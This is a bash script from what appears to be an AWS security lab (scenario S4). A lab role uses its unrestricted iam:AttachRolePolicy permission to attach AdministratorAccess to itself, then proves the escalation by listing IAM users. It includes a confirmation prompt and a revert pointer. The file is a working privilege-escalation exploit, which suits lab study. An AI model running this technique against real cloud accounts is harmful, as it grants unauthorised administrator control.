#!/usr/bin/env bash
# S4 attack: a role attaches AdministratorAccess to ITSELF, because its iam:AttachRolePolicy
# grant has no condition limiting which policy can be attached. See scenarios/GROUND_TRUTH.md.
#
# Set AUTO_YES=1 to skip the confirmation prompt (used by attacks/run_remaining.sh).
set -euo pipefail

region=${AWS_REGION:-us-east-1}
account_id=$(aws sts get-caller-identity --query Account --output text)
role_arn="arn:aws:iam::${account_id}:role/lab-s4-start"
admin_policy_arn="arn:aws:iam::aws:policy/AdministratorAccess"

echo "Account:      $account_id"
echo "Target role:  $role_arn"
echo

if [ "${AUTO_YES:-}" != "1" ]; then
  read -r -p "This will attach AdministratorAccess to lab-s4-start in YOUR lab account. Continue? [y/N] " ans
  [[ "$ans" == "y" || "$ans" == "Y" ]] || { echo "aborted"; exit 1; }
fi

echo "== Step 1: assume lab-s4-start =="
creds=$(aws sts assume-role --role-arn "$role_arn" --role-session-name s4-attack \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
read -r ak sk st <<<"$creds"
export AWS_ACCESS_KEY_ID=$ak AWS_SECRET_ACCESS_KEY=$sk AWS_SESSION_TOKEN=$st
echo "ok: assumed $role_arn"

echo "== Step 2: before escalation, prove the role cannot list users =="
if aws iam list-users --region "$region" >/dev/null 2>&1; then
  echo "WARNING: lab-s4-start can already list users before the attack. Investigate before continuing."
else
  echo "ok: denied, as expected"
fi

echo "== Step 3: attach AdministratorAccess to lab-s4-start using its own (vulnerable) permission =="
aws iam attach-role-policy --role-name lab-s4-start --policy-arn "$admin_policy_arn"
echo "ok: policy attached"

echo "== Step 4: prove escalation: list IAM users AS lab-s4-start =="
# IAM policy attachments are eventually consistent (see S1's and S3's retry results).
ok=0
for i in 1 2 3 4 5 6; do
  if aws iam list-users --region "$region" --query 'Users[].UserName' --output text 2>/tmp/s4_err; then
    ok=1
    break
  fi
  echo "  not yet (attempt $i/6): $(tail -1 /tmp/s4_err)"
  sleep 10
done
rm -f /tmp/s4_err
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN

if [ "$ok" = 1 ]; then
  echo "ESCALATION CONFIRMED: lab-s4-start can now list IAM users."
else
  echo "STILL DENIED after ~60s."
fi

echo
echo "== Done. To revert, run: =="
echo "  attacks/revert_detach_policy.sh lab-s4-start $admin_policy_arn"
